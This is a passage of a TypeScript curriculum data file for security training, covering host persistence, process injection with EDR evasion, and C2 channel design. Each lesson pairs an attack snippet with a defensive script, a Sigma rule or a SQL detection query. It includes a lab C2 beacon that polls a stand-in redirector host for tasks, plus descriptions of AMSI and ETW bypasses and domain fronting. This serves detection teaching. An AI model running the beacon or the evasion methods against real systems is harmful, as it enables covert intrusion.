import type { Technique } from "@/types/curriculum";

export const stage10Techniques: Technique[] = [
  {
    id: 122,
    slug: "122-host-persistence-scheduled-tasks-wmi",
    stageId: 10,
    title: "Host Persistence: Run Keys, Scheduled Tasks, Services & WMI Subscriptions",
    type: "Offensive",
    difficulty: "Intermediate",
    summary:
      "Getting durable host and account persistence with Run keys, scheduled tasks, services, WMI event subscriptions, Linux systemd units, and cloud identity objects, then detecting each mechanism from the artifact it must write.",
    mentalModel:
      "Persistence is a registration problem, not a payload problem: every durable mechanism is a legitimate operating-system extension point that the attacker must write to once. Each extension point leaves a distinct durable artifact: a registry value, a task XML file, a service ImagePath, a WMI filter-to-consumer binding, a unit file, or an added credential. A defender who lists the extension points and their write history therefore faces a finite detection surface. The attacker's advantage is that only one of dozens of extension points has to stay unmonitored.",
    instantExamples: {
      small:
        "An unapproved startup registration in user-scoped `HKCU` config launches on every logon; diffing against `approved-autostart.json` flags the drift immediately.",
      tricky:
        "An identity-level persistence object such as an unauthorized `AD CS` certificate or federated `OAuth` credential survives host reimaging, requiring directory audits alongside endpoint baselines.",
    },
    standards: [
      "MITRE ATT&CK: TA0003 Persistence (T1547.001, T1053.005, T1543.003, T1546.003, T1543.002)",
      "MITRE D3FEND: D3-SICA (System Configuration Analysis)",
      "NIST SP 800-123: Server Security",
    ],
    subtopics: [
      {
        title: "Registry Autostart Extension Points",
        explanation:
          "Run, RunOnce, and RunServices keys exist per-user (HKCU) and per-machine (HKLM). The same autostart class continues in services, drivers, Winlogon shell and userinit values, AppInit_DLLs, IFEO debugger hijacks, and screensaver and print-monitor keys. Writing to HKCU needs only the logged-on user's token, so a low-privilege foothold is enough.",
        keyMechanism:
          "At logon or boot, the loader (userinit, winlogon, smss, or explorer) reads the registered value and runs the path it points to, with the loader's privileges and no signature check on the value data.",
        example:
          "User-scoped `HKCU` startup entries run under the standard user token at logon, so compliance checks must inventory both `HKCU` and `HKLM` autostart scopes.",
      },
      {
        title: "Scheduled Tasks, Services and WMI Subscriptions",
        explanation:
          "Task Scheduler XML definitions give logon, boot, idle, and event triggers plus a hidden setting, and task files stay in System32\\Tasks. Service creation needs elevation but yields SYSTEM execution. A WMI permanent event subscription pairs an event filter with a consumer to run code on a recurring or event-driven trigger.",
        keyMechanism:
          "The trigger is the persistence: schtasks, the Service Control Manager (SCM), and the WMI repository all survive reboot and reload their registration from disk, so the payload runs again with no attacker action.",
        example:
          "Persistent OS triggers reload across reboots via `TaskScheduler`, `SCM`, or `root\\subscription`, making declarative inventory diffs across all three stores essential.",
      },
      {
        title: "Linux and Container Persistence",
        explanation:
          "On Linux, systemd unit files and timers, cron and at jobs, LD_PRELOAD through /etc/ld.so.preload, shell profile and rc files, authorized_keys lines, and PAM modules cover the same autostart classes. Containers add sidecar mutation, admission-webhook backdoors, and malicious init-container or postStart lifecycle hooks.",
        keyMechanism:
          "Any file read by an init system, a login shell, or the dynamic linker becomes an execution trigger, so file-integrity monitoring on those paths matters more than process monitoring.",
        example:
          "An unapproved `systemd` unit, `cron` job, or dynamic-linker preload rule re-triggers on startup, which `FIM` and immutable container admission policies catch early.",
      },
      {
        title: "Identity and Account Persistence",
        explanation:
          "Identity and identity-provider objects survive host rebuilds entirely: added users and group memberships, AD CS certificate enrollment for a principal the attacker controls, added federated identity credentials, new OAuth applications with mail or file scopes, added service principals, and registered devices.",
        keyMechanism:
          "The credential itself is the implant: a certificate, refresh token, or app secret grants re-entry after every password reset and every reimage of the endpoint.",
        example:
          "Adding a federated credential or `OAuth` client secret grants durable cloud re-entry independent of any host, requiring identity-provider change governance.",
      },
    ],
    practicalExample: {
      title: "Auditing Autostart Extension Points vs. Enforcing Registration Allowlists",
      scenario:
        "A workstation fleet and a Linux server fleet both permit arbitrary user-level autostart registration. An auditor must inventory every live registration and compare it against an approved baseline before an attacker uses one of the unmonitored classes.",
      vulnerableOrAttack: {
        language: "powershell",
        filename: "enumerate-autostart-surface.ps1",
        code: `# Inventory the autostart classes an attacker can register against
$runKeys = @(
  "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
  "HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
  "HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce"
)
foreach ($key in $runKeys) {
  Get-ItemProperty -Path $key -ErrorAction SilentlyContinue |
    Select-Object -Property * -ExcludeProperty PS* |
    ForEach-Object { $_.PSObject.Properties | Where-Object { $_.Name -notmatch "^PS" } }
}
Get-ScheduledTask | Where-Object { $_.TaskPath -notmatch "^\\\\Microsoft\\\\" } |
  Select-Object TaskName, TaskPath, State
Get-CimInstance Win32_Service | Where-Object { $_.PathName -notmatch "System32" } |
  Select-Object Name, PathName, StartMode
Get-CimInstance -Namespace root\\subscription -ClassName __EventConsumer |
  Select-Object Name, __CLASS`,
        annotation:
          "Enumerates the registration classes rather than searching for known malware names: user and machine Run keys, non-Microsoft scheduled tasks, services with non-system binaries, and WMI permanent event consumers.",
      },
      hardenedOrDefense: {
        language: "powershell",
        filename: "Invoke-AutostartBaseline.ps1",
        code: `# Fail closed on unapproved autostart registrations
$approved = Get-Content -Raw -Path .\\approved-autostart.json | ConvertFrom-Json

function Get-AutostartInventory {
  $entries = @()
  foreach ($key in @(
    "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
    "HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
  )) {
    $props = Get-ItemProperty -Path $key -ErrorAction SilentlyContinue
    if ($props) {
      $props.PSObject.Properties |
        Where-Object { $_.Name -notmatch "^PS" } |
        ForEach-Object { $entries += [pscustomobject]@{ Source = $key; Name = $_.Name; Path = $_.Value } }
    }
  }
  Get-ScheduledTask | Where-Object { $_.TaskPath -notmatch "^\\\\Microsoft\\\\" } | ForEach-Object {
    $action = $_.Actions | Select-Object -First 1
    $entries += [pscustomobject]@{ Source = "TaskScheduler"; Name = $_.TaskName; Path = $action.Execute }
  }
  return $entries
}

$drift = Get-AutostartInventory | Where-Object {
  $approved.paths -notcontains $_.Path
}
if ($drift.Count -gt 0) {
  $drift | ConvertTo-Json | Out-File -FilePath .\\autostart-drift.json
  throw "Autostart drift detected: $($drift.Count) unapproved registrations"
}`,
        annotation:
          "Treats autostart as a declarative allowlist: any registration whose executable path is absent from the approved baseline fails the run and produces a drift report, so new persistence cannot pass a routine compliance check.",
      },
      walkthrough: [
        "List all autostart classes on a lab host: Run keys, non-Microsoft scheduled tasks, services, WMI consumers, systemd units, and cron jobs.",
        "Record the executable path and signing status of every registration. Store the approved set in a version-controlled baseline file.",
        "Create one benign test registration in each class and confirm the check fails with a drift report that names the new entry.",
        "Add the test registration to the baseline and confirm the check passes. Remove the test artifact and confirm the run is clean.",
      ],
    },
    caveats: [
      {
        title: "Run Key Alone Misses Most Modern Persistence",
        detail:
          "Monitoring only HKCU and HKLM Run keys detects a shrinking minority of persistence. Scheduled tasks, WMI subscriptions, service ImagePath edits, COM hijacks, and cloud identity additions survive the same reboot without touching a Run key, so a Run-key-only allowlist gives false confidence.",
        example:
          "Monitoring only `Run` values misses scheduled tasks, `Win32_Service` path edits, and cloud identity changes, leaving blind spots after routine triage.",
      },
      {
        title: "Task Scheduler Hidden Flag and Deleted Task Files",
        detail:
          "A task can use the hidden setting, so it does not show in the Task Scheduler GUI. Deleting the XML file under System32\\Tasks leaves an orphaned registration in the registry that the service still runs. Compare registry task cache entries against task files instead of trusting one source.",
        example:
          "Checking only the Task Scheduler UI misses hidden or file-removed tasks still cached by `TaskScheduler`, so audits cross-check `Get-ScheduledTask` against task storage.",
      },
      {
        title: "Legitimate Software Registers in the Same Classes",
        detail:
          "Updaters, VPN clients, input-method editors, and vendor agents legitimately create per-user Run values and scheduled tasks, so raw enumeration is noisy. Baseline the fleet before you alert, and alert on new registrations or on path and signer changes, not on existence.",
        example:
          "Signed updaters and VPN clients routinely update `Run` entries and tasks, so alerting on `autostart-drift.json` diffs and signer changes cuts false positives.",
      },
    ],
    edgeCases: [
      {
        title: "Persistence Surviving Reimage via Identity Objects",
        scenario:
          "The host is wiped and rebuilt, but the attacker already added a certificate for AD CS enrollment, a federated identity credential on an app registration, or a device object, so re-entry needs no host artifact.",
        mitigation:
          "Audit directory and identity-provider writes as strictly as host autostart: alert on new certificate enrollments for privileged principals, new federated credentials, new app secrets, and new device registrations.",
        example:
          "Reimaging an endpoint fails to evict access while a rogue `AD CS` enrollment or federated `service principal` credential stays active in the directory.",
      },
      {
        title: "WMI Subscription Consumer Without a File on Disk",
        scenario:
          "A permanent WMI event subscription stores its consumer command inside the WMI repository. A file scanner finds nothing on disk, yet the consumer runs again after reboot.",
        mitigation:
          "Query root\\subscription for __EventFilter, __FilterToConsumerBinding, and all __EventConsumer subclasses, and alert on any new binding outside an approved set.",
        example:
          "File-only scanners miss repository-resident `WMI` bindings under `root\\subscription`, so defenders audit active `__EventConsumer` registrations directly.",
      },
      {
        title: "Leftover Artifacts Blunt Cleanup",
        scenario:
          "After you remove a Run value, the StartupApproved\\Run keys and the MUICache and ComDlg32\\LastVisited entries keep evidence of the old path. Cleanup looks complete, but forensic artifacts and sometimes re-creation logic remain.",
        mitigation:
          "Include StartupApproved, UserAssist, and MUICache in the investigation scope, and verify removal by re-running the inventory instead of assuming the delete succeeded.",
        example:
          "Deleting a startup entry without auditing `StartupApproved` and `MUICache` or re-running `Invoke-AutostartBaseline.ps1` leaves secondary recovery triggers unchecked.",
      },
    ],
    detection: [
      {
        source: "Windows Registry and Task Scheduler Auditing",
        signal:
          "New values under Run, RunOnce, or Winlogon keys, new non-Microsoft task XML files with logon or boot triggers, and service ImagePath changes pointing outside System32 or Program Files.",
        example:
          "Configuration-audit alert flagging an unapproved `Run` registration or non-baseline `TaskScheduler` trigger added outside a change window.",
      },
      {
        source: "WMI Repository and PowerShell Operational Logs",
        signal:
          "Creation of __FilterToConsumerBinding objects in root\\subscription, and script-block content containing Register-WmiEvent, Set-WmiInstance, or schtasks with a /sc onlogon trigger.",
        example:
          "Persistence alert recording an unapproved `root\\subscription` binding or scripted scheduler registration absent from `approved-autostart.json`.",
      },
      {
        source: "Linux File Integrity Monitoring",
        signal:
          "Writes to /etc/systemd/system, /etc/cron.d, /etc/ld.so.preload, /etc/pam.d, or user authorized_keys and profile files outside a change window.",
        example:
          "Host `auditd` and `FIM` alert capturing an unauthorized write to `systemd` unit directories, `cron` schedules, or login profile files.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Build an isolated Windows and Linux lab VM, register one benign persistence artifact per class, and prove that a declarative autostart allowlist plus file-integrity monitoring detects every one.",
      tools: ["Autoruns", "Sysinternals Sysmon", "PowerShell ScheduledTasks", "auditd", "Wazuh"],
      verificationSteps: [
        "Create a benign HKCU Run value and confirm the check reports it as drift.",
        "Create a hidden scheduled task with an onlogon trigger and confirm the inventory lists it.",
        "Register a WMI permanent event consumer and confirm the root\\subscription query surfaces it.",
        "Add a systemd unit on the Linux VM and confirm file-integrity monitoring flags the new file within one scan cycle.",
      ],
    },
    relatedIds: [57, 58, 102, 108],
  },
  {
    id: 123,
    slug: "123-process-injection-edr-evasion",
    stageId: 10,
    title: "Process Injection, Shellcode Staging & EDR Telemetry Evasion",
    type: "Both",
    difficulty: "Advanced",
    summary:
      "How remote threads, APC and section injection, process hollowing, and the userland hook, AMSI, and ETW bypasses run payloads inside trusted processes, plus the kernel telemetry and memory-scan controls that survive userland unhooking.",
    mentalModel:
      "Endpoint detection depends on interception points inside the process itself: userland API hooks, the AMSI provider loaded into the process, and the ETW session the sensor reads. Anything that can write to its own process memory can also disable those points, so reliable detection sits in the kernel callback, the process and image lineage, and the memory region itself. Injection turns plain code execution into execution with a better reputation.",
    instantExamples: {
      small:
        "Running code inside a signed host binary borrows that process's trust, yet kernel memory scans still expose unbacked `RWX` regions.",
      tricky:
        "Disabling in-process `AMSI` or `ETW` stubs blinds userland hooks, whereas `HVCI`, `PPL`, and `ETW-Ti` kernel telemetry remain outside the tampered address space.",
    },
    standards: [
      "MITRE ATT&CK: T1055 Process Injection (T1055.002, T1055.004, T1055.012), T1562.001, T1027",
      "MITRE D3FEND: D3-PSA (Process Spawn Analysis), D3-EAL (Executable Allowlisting)",
      "CWE-693: Protection Mechanism Failure",
    ],
    subtopics: [
      {
        title: "Remote Allocation and Thread Injection",
        explanation:
          "Classic injection opens a handle to the target process, allocates memory there, writes the payload, and starts a thread in it. Variants use APCs, thread-context hijacking, or section mapping to avoid the allocate-write-create-thread triad that behavioural rules key on.",
        keyMechanism:
          "The payload runs with the target process's identity and token, so a payload inside a signed system binary is attributed to that binary by process-lineage detection and by most allowlists.",
        example:
          "Cross-process execution inherits the target binary's token and lineage, so `EDR` rules monitor remote memory allocation rights and call-stack provenance rather than image names alone.",
      },
      {
        title: "Hollowing, Doppelganging and Module Stomping",
        explanation:
          "Process hollowing starts a suspended legitimate process and swaps its image before the first resume. Process doppelganging uses transactional NTFS file replacement, and module stomping loads a legitimate DLL and overwrites its mapped code section with payload code.",
        keyMechanism:
          "The on-disk image and the loaded image no longer match, so a hash check of the executable passes while memory holds different code.",
        example:
          "Overwriting a suspended image or loaded `DLL` causes in-memory code to diverge from the signed on-disk file, which memory-integrity scans like `HollowsHunter` reveal.",
      },
      {
        title: "AMSI, ETW and Userland Hook Bypass",
        explanation:
          "AMSI scans script and in-memory content through a provider loaded into the process, and ETW feeds .NET and PowerShell telemetry to the sensor. An attacker patches the provider entry point, unhooks ntdll by remapping a clean copy, or uses direct and indirect syscalls so the hooked stub never runs.",
        keyMechanism:
          "All three interception layers live in userland and are writable by the process they watch, so a bypass just needs the in-memory patch address. It defeats instrumentation, not a security boundary.",
        example:
          "Because `amsi.dll` and userland `ntdll.dll` hooks reside inside writable process memory, mature architectures treat them as supplemental sensors rather than security boundaries.",
      },
      {
        title: "Kernel-Level Controls and Memory Telemetry",
        explanation:
          "HVCI and kernel-mode code integrity block unsigned kernel code and many vulnerable-driver tricks, protected process light shields LSASS, and ETW Threat-Intelligence providers, kernel callbacks, and periodic memory scanning watch behaviour below userland.",
        keyMechanism:
          "Kernel callbacks and memory scanning do not need the target process to cooperate, so they stay reliable exactly where userland hooks fail.",
        example:
          "Enforcing `HVCI`, `PPL` for `lsass.exe`, and `ETW-Ti` callbacks preserves detection and containment even when userland instrumentation is neutralized.",
      },
    ],
    practicalExample: {
      title: "Detecting Self-Modifying Interception Bypass vs. Hardening the Sensor Path",
      scenario:
        "A lab endpoint has a userland-hooking EDR sensor. A red-team exercise must show whether a bypass is detectable, and a blue-team exercise must add a detection that does not rely on the hook that gets removed.",
      vulnerableOrAttack: {
        language: "csharp",
        filename: "BypassSurfaceCheck.cs",
        code: `// Lab-only: locate the interception points a userland bypass would target
using System;
using System.Diagnostics;
using System.Runtime.InteropServices;

class BypassSurfaceCheck
{
    [DllImport("kernel32", CharSet = CharSet.Ansi, SetLastError = true)]
    static extern IntPtr GetProcAddress(IntPtr hModule, string procName);

    [DllImport("kernel32", CharSet = CharSet.Ansi, SetLastError = true)]
    static extern IntPtr GetModuleHandle(string moduleName);

    [DllImport("kernel32", SetLastError = true)]
    static extern bool ReadProcessMemory(
        IntPtr hProcess, IntPtr baseAddress, byte[] buffer, int size, out int read);

    static void Main()
    {
        var ntdll = GetModuleHandle("ntdll.dll");
        var amsi = GetModuleHandle("amsi.dll");
        var etw = GetModuleHandle("ntdll.dll");

        Console.WriteLine($"ntdll at 0x{ntdll.ToInt64():X}");
        Console.WriteLine($"AmsiScanBuffer stub at 0x{GetProcAddress(amsi, "AmsiScanBuffer").ToInt64():X}");
        Console.WriteLine($"EtwEventWrite stub at 0x{GetProcAddress(etw, "EtwEventWrite").ToInt64():X}");

        // Compare the in-memory stub prologue with the on-disk image to spot hooks
        var self = Process.GetCurrentProcess().Handle;
        var stub = GetProcAddress(amsi, "AmsiScanBuffer");
        var prologue = new byte[8];
        ReadProcessMemory(self, stub, prologue, prologue.Length, out _);
        Console.WriteLine("AmsiScanBuffer prologue: " + BitConverter.ToString(prologue));
    }
}`,
        annotation:
          "Resolves the AMSI and ETW entry points and reads the in-memory prologue, showing which interception stubs the sensor patched and whether a bypass would leave an observable gap from the on-disk image.",
      },
      hardenedOrDefense: {
        language: "yaml",
        filename: "sigma-memory-region-anomaly.yml",
        code: `title: Writable Executable Memory Region With Private Backing
id: 3f7c1e42-5b9d-4a1c-8e2f-6d0a9b4c7e15
status: experimental
description: Detects private executable memory regions that are not backed by an image on disk
logsource:
  category: process_creation
  product: windows
detection:
  selection_alloc:
    EventID: 10
    CallTrace|contains: 'UNKNOWN'
    GrantedAccess|contains:
      - '0x40'
      - '0x1F0FFF'
  selection_target:
    TargetImage|endswith:
      - '\\\\explorer.exe'
      - '\\\\svchost.exe'
      - '\\\\lsass.exe'
      - '\\\\spoolsv.exe'
  filter_signed:
    SourceImage|startswith: 'C:\\\\Program Files\\\\'
  condition: selection_alloc and selection_target and not filter_signed
fields:
  - SourceImage
  - TargetImage
  - GrantedAccess
falsepositives:
  - Just-in-time debuggers and accessibility tooling
level: high`,
        annotation:
          "Watches the memory operation, not the API name: it flags cross-process access with executable rights against high-value targets plus an unbacked call trace, so renaming or unhooking the injection API does not avoid it.",
      },
      walkthrough: [
        "Enable Sysmon with process-access, image-load, and memory events plus the ETW Threat-Intelligence providers on a lab VM.",
        "Run the harmless entry-point inspection program and confirm the sensor logs the cross-process access and the module load.",
        "Deploy the Sigma rule and confirm it fires when a benign calculator payload is injected into a target process.",
        "Turn on HVCI and protected process light for LSASS, then repeat the same injection path and confirm it fails or raises a blocked-operation event.",
      ],
    },
    caveats: [
      {
        title: "Userland-Only Sensors Are Structurally Bypassable",
        detail:
          "If an EDR keeps all detection in userland hooks, any operator who remaps a clean ntdll or issues direct syscalls can evade it. Treat hook-based alerts as partial coverage, and demand kernel callbacks, ETW TI, or memory scanning for high-severity claims.",
        example:
          "Detections tied solely to userland `ntdll.dll` hooks fail against direct kernel calls, making `ETW-Ti` and kernel callbacks mandatory for high-confidence alerts.",
      },
      {
        title: "Driver Blocklists Lag Behind Abuse",
        detail:
          "Bring-your-own-vulnerable-driver attacks use signed drivers, and a driver lands on the blocklist only after someone discloses the abuse. Enforce the Microsoft vulnerable driver blocklist in update mode and pair it with WDAC (Windows Defender Application Control) instead of either alone.",
        example:
          "Abused signed drivers bypass static blocklists until revoked, so pairing the Microsoft driver blocklist with `WDAC` allowlisting narrows the exposure window.",
      },
      {
        title: "Memory Scans Produce Benign Detections",
        detail:
          "Just-in-time compilers, protected browsers, and some accessibility tools legitimately create executable private memory. Scanning without an allowlist of known-good producers floods the stream with findings, so teams retire the alert.",
        example:
          "Browsers and `JIT` runtimes legitimately allocate private executable pages, so memory rules require signer-scoped exclusions to avoid alert fatigue.",
      },
    ],
    edgeCases: [
      {
        title: "Injection Into a Protected Process",
        scenario:
          "The target runs under protected process light, so cross-process allocation fails with access denied, and the operator moves to a weaker target such as a browser child process.",
        mitigation:
          "Do not treat the blocked attempt as the only signal: alert on the failed cross-process access itself, because the denial is evidence of an injection attempt.",
        example:
          "When `PPL` denies cross-process access to `lsass.exe`, alerting on the rejected handle request catches the attempt before the actor pivots to a browser process.",
      },
      {
        title: "ETW Session Tampering Rather Than Provider Patching",
        scenario:
          "Instead of patching EtwEventWrite, the operator stops or reconfigures the ETW session or removes the provider registration, which silently lowers telemetry without touching any code.",
        mitigation:
          "Monitor ETW session state and provider enablement as configuration, and alert when security-relevant providers are disabled outside a change window.",
        example:
          "Stopping or modifying an `ETW` trace session drops telemetry silently without altering executable code, requiring audit monitoring of `ETW` provider state.",
      },
      {
        title: "Legitimate Debuggers and Accessibility Tools",
        scenario:
          "A developer attaches a debugger to a production service, or a screen reader injects into application processes, and the access patterns match an injection.",
        mitigation:
          "Allowlist by signer and by approved change window instead of suppressing the target process entirely, so a real injection into that process stays visible.",
        example:
          "Signed debuggers and assistive tools trigger cross-process access rules, so teams scope `Sigma` exclusions by code signer and change window rather than target binary.",
      },
    ],
    detection: [
      {
        source: "EDR Process Access and Memory Telemetry",
        signal:
          "Cross-process access requesting executable rights against browser, credential, or system processes, followed by an unbacked executable memory region in the target.",
        example:
          "Endpoint `EDR` alert correlating privileged cross-process access with a newly allocated unbacked executable memory region in a sensitive host process.",
      },
      {
        source: "Windows Defender and AMSI Operational Logs",
        signal:
          "AMSI provider load failures or scan results returning an unexpected error code, and script blocks that resolve AmsiScanBuffer or EtwEventWrite addresses.",
        example:
          "Tamper-protection alert reporting an anomalous `AMSI` scan failure or provider load error during script execution.",
      },
      {
        source: "Kernel Callback and Image Load Telemetry",
        signal:
          "Image loads of unsigned or path-mismatched modules into high-value processes, and thread creation in a remote process where the start address is not backed by a mapped image.",
        example:
          "Kernel-callback telemetry flagging an unsigned `DLL` load or remote thread whose start address lacks a disk-backed image.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Run a local Windows VM with Sysmon, enable ETW Threat-Intelligence, and compare detection results for a benign payload injected with and without userland unhooking to measure what each telemetry layer actually catches.",
      tools: ["Sysmon", "Process Hacker", "HollowsHunter", "Moneta", "Sigma"],
      verificationSteps: [
        "Confirm Sysmon Event ID 10 records cross-process access with executable rights during the lab injection.",
        "Confirm the Sigma rule fires on the injection and stays quiet when a signed debugger attaches to the same process.",
        "Confirm HVCI blocks an unsigned driver load attempt and raises a code-integrity event.",
        "Confirm protected process light denies access to the protected target and logs the failed access.",
      ],
    },
    relatedIds: [103, 104, 108, 122],
  },
  {
    id: 124,
    slug: "124-command-and-control-infrastructure",
    stageId: 10,
    title: "Command and Control Infrastructure & Covert Channel Design",
    type: "Offensive",
    difficulty: "Advanced",
    summary:
      "Designing and detecting resilient C2 channels: beacon jitter and sleep, HTTPS malleable profiles, domain fronting, DNS tunnelling, legitimate-service abuse, and redirector topology, evaluated through the network metadata that survives encryption.",
    mentalModel:
      "Encrypted C2 payloads are effectively opaque, so detection must operate on the shape of the traffic rather than its content: connection periodicity, jitter distribution, packet and request size regularity, TLS fingerprint, domain age and reputation, destination ASN, and the ratio of upstream to downstream bytes. The operator's constraint is that a channel must be both reliable enough to task and quiet enough to blend, and every mechanism that improves reliability (fixed intervals, consistent sizes, stable infrastructure) also creates the statistical regularity a defender can measure.",
    instantExamples: {
      small:
        "Encrypted outbound polling still stands out in `NetFlow` telemetry when inter-arrival `gap_cv` and outbound `size_cv` stay tightly clustered.",
      tricky:
        "Routing command channels through a reputable `CDN` edge or approved `SaaS` API neutralizes domain reputation lists, shifting detection to subnet baselines and `JA4` mismatches.",
    },
    standards: [
      "MITRE ATT&CK: TA0011 Command and Control (T1071.001, T1071.004, T1090, T1090.004, T1572, T1568.002)",
      "MITRE D3FEND: D3-NTA (Network Traffic Analysis), D3-DNSDL (DNS Denylisting)",
      "NIST SP 800-137: Information Security Continuous Monitoring",
    ],
    subtopics: [
      {
        title: "Beacon Semantics: Sleep, Jitter and Tasking",
        explanation:
          "Implants poll a controller at a configured interval with a jitter percentage, then pull queued tasks. Long sleeps reduce detection probability but increase operator latency, so real intrusions often use a fast check-in early and slow down after establishing access.",
        keyMechanism:
          "The beacon is a periodic client-initiated connection, which means the server never needs inbound reachability and the channel survives NAT, egress filtering, and changing victim IP addresses.",
        example:
          "Client-initiated polling crosses `NAT` and egress firewalls cleanly, yet bounded jitter still produces low-variance intervals measurable in `proxy_flows`.",
      },
      {
        title: "Protocol Selection and Malleable Profiles",
        explanation:
          "C2 rides HTTPS, WebSockets, DNS, SMB named pipes, or a legitimate third-party API. Malleable profiles define URI paths, headers, user-agent strings, and body encodings so the request resembles the traffic of a real application in that environment.",
        keyMechanism:
          "Indistinguishability is contextual: a profile that blends in a marketing team's laptop fleet looks anomalous on a database subnet, so defenders baseline per segment rather than globally.",
        example:
          "An `HTTPS` profile mimicking workstation browsing blends on laptop VLANs but triggers immediate anomalies when emitted from an isolated `DB` subnet.",
      },
      {
        title: "Redirectors, Domain Fronting and CDN Abuse",
        explanation:
          "A redirector is a cheap, disposable hop that filters unwanted traffic (scanners, sandboxes, defenders) before forwarding to the real team server. Domain fronting and CDN-fronted workers place the controller behind a large shared edge so the visible destination is a reputable provider.",
        keyMechanism:
          "The defender sees a connection to a high-reputation CDN or cloud ASN, so domain and IP reputation signals are neutralized while the actual controller stays hidden one hop behind.",
        example:
          "Disposable proxy hops behind shared `CDN` edges mask controller reputation, forcing defenders to correlate `ASN` metadata with host process lineage.",
      },
      {
        title: "Covert Channels and Legitimate-Service Abuse",
        explanation:
          "DNS tunnelling encodes data in query labels, and legitimate-service abuse hides tasking in cloud storage, paste sites, code repositories, or messaging APIs, so the destination is an approved SaaS provider.",
        keyMechanism:
          "Allowlisting by destination breaks down when the destination is a service the business genuinely uses, which pushes detection back to volume, entropy, and behavioural ratios.",
        example:
          "Encoding channel traffic inside `DNS` labels or enterprise `SaaS` APIs bypasses domain allowlists, elevating query entropy and byte-ratio anomalies to primary signals.",
      },
    ],
    practicalExample: {
      title: "Measuring Beacon Regularity vs. Detecting It From Flow Metadata",
      scenario:
        "A lab implant beacons over HTTPS to a redirector with jitter. The blue team must detect the channel without decrypting it, using only flow records and TLS metadata.",
      vulnerableOrAttack: {
        language: "python",
        filename: "lab_beacon.py",
        code: `import random
import time
import urllib.request

TEAM_SERVER = "https://redirector.lab.example"
SLEEP_SECONDS = 60
JITTER_PERCENT = 20


def check_in(session_id: str) -> None:
    """Lab implant: jittered HTTPS check-in that pulls queued tasks."""
    jitter = SLEEP_SECONDS * (JITTER_PERCENT / 100.0)
    delay = SLEEP_SECONDS + random.uniform(-jitter, jitter)

    request = urllib.request.Request(
        f"{TEAM_SERVER}/api/v2/assets/{session_id}/status",
        headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"},
    )
    with urllib.request.urlopen(request, timeout=15) as response:
        task = response.read()
        if task:
            print(f"task received: {len(task)} bytes")
    time.sleep(delay)


if __name__ == "__main__":
    while True:
        check_in("a41f9c2e")
        break`,
        annotation:
          "Shows the two properties a defender can measure without decryption: a narrow inter-connection interval distribution around a fixed base, and a request size and path pattern that repeats far more consistently than human browsing.",
      },
      hardenedOrDefense: {
        language: "sql",
        filename: "beacon-periodicity-detection.sql",
        code: `-- Score outbound flows by periodicity and size regularity per destination
WITH sessions AS (
  SELECT
    src_ip,
    dst_host,
    COUNT(*) AS conn_count,
    COUNT(DISTINCT DATE_TRUNC('minute', ts)) AS active_minutes,
    AVG(bytes_out) AS avg_bytes_out,
    STDDEV(bytes_out) AS sd_bytes_out,
    AVG(EXTRACT(EPOCH FROM ts - LAG(ts) OVER (
      PARTITION BY src_ip, dst_host ORDER BY ts))) AS avg_gap_seconds,
    STDDEV(EXTRACT(EPOCH FROM ts - LAG(ts) OVER (
      PARTITION BY src_ip, dst_host ORDER BY ts))) AS sd_gap_seconds
  FROM proxy_flows
  WHERE ts > NOW() - INTERVAL '24 hours'
  GROUP BY src_ip, dst_host
)
SELECT
  src_ip,
  dst_host,
  conn_count,
  ROUND(avg_gap_seconds, 1) AS avg_gap_seconds,
  ROUND(COALESCE(sd_gap_seconds, 0) / NULLIF(avg_gap_seconds, 0), 3) AS gap_cv,
  ROUND(COALESCE(sd_bytes_out, 0) / NULLIF(avg_bytes_out, 0), 3) AS size_cv
FROM sessions
WHERE conn_count >= 20
  AND active_minutes >= 10
  AND COALESCE(sd_gap_seconds, 0) / NULLIF(avg_gap_seconds, 0) < 0.35
  AND COALESCE(sd_bytes_out, 0) / NULLIF(avg_bytes_out, 0) < 0.30
ORDER BY conn_count DESC;`,
        annotation:
          "Flags destinations whose inter-arrival and outbound-size distributions are too regular for human-driven traffic, using coefficients of variation instead of raw thresholds so the rule transfers across environments.",
      },
      walkthrough: [
        "Run the lab beacon against a local redirector and capture the resulting proxy or firewall flow records.",
        "Compute the inter-arrival coefficient of variation for the beacon destination and compare it with a normal browsing destination.",
        "Tune the rule thresholds until the beacon is flagged and ordinary SaaS polling traffic is not, documenting both false positives.",
        "Add a second lab channel over DNS and confirm the DNS volume and entropy signals catch it independently of the HTTPS rule.",
      ],
    },
    caveats: [
      {
        title: "Legitimate Software Beacons Constantly",
        detail:
          "Endpoint agents, updaters, chat clients, and telemetry SDKs check in on fixed intervals, so periodicity alone is one of the highest-volume false positives in network detection. Combine periodicity with destination reputation, domain age, and per-segment baselining before alerting.",
        example:
          "Endpoint agents and telemetry SDKs check in on rigid schedules, so `gap_cv` alerts need domain-age and per-segment baselines to stay actionable.",
      },
      {
        title: "Jitter and Sleep Are Not a Detection Boundary",
        detail:
          "Increasing jitter reduces the strength of the periodicity signal but does not remove it, because a channel must remain predictable enough for an operator to task. Detection based only on perfectly fixed intervals is easy to evade; use distribution shape, not exact equality.",
        example:
          "Randomized sleep breaks fixed-interval checks while preserving bounded variance, so dispersion metrics like `gap_cv < 0.35` outperform exact-timer rules.",
      },
      {
        title: "TLS 1.3 and ECH Reduce Metadata Further",
        detail:
          "Encrypted Client Hello and pinned TLS 1.3 remove SNI visibility, leaving only destination IP, ASN, timing, and volume. Plan detection around flow metadata and JA4-class fingerprints rather than relying on SNI or certificate fields.",
        example:
          "When `TLS 1.3` and `ECH` obscure `SNI` values, network defense relies on flow timing, byte-ratio symmetry, destination `ASN`, and `JA4` fingerprints.",
      },
    ],
    edgeCases: [
      {
        title: "C2 Through an Approved SaaS Provider",
        scenario:
          "Tasking is delivered through a cloud storage bucket or messaging API the organisation already allows, so destination allowlisting and domain reputation both return benign.",
        mitigation:
          "Alert on the behavioural side instead: an internal server subnet querying a consumer SaaS API, or a volume and timing profile inconsistent with that provider's normal use.",
        example:
          "A backend server polling an approved consumer `SaaS` API passes allowlists yet violates expected east-west and egress subnet profiles.",
      },
      {
        title: "Redirector Filtering Defensive Probes",
        scenario:
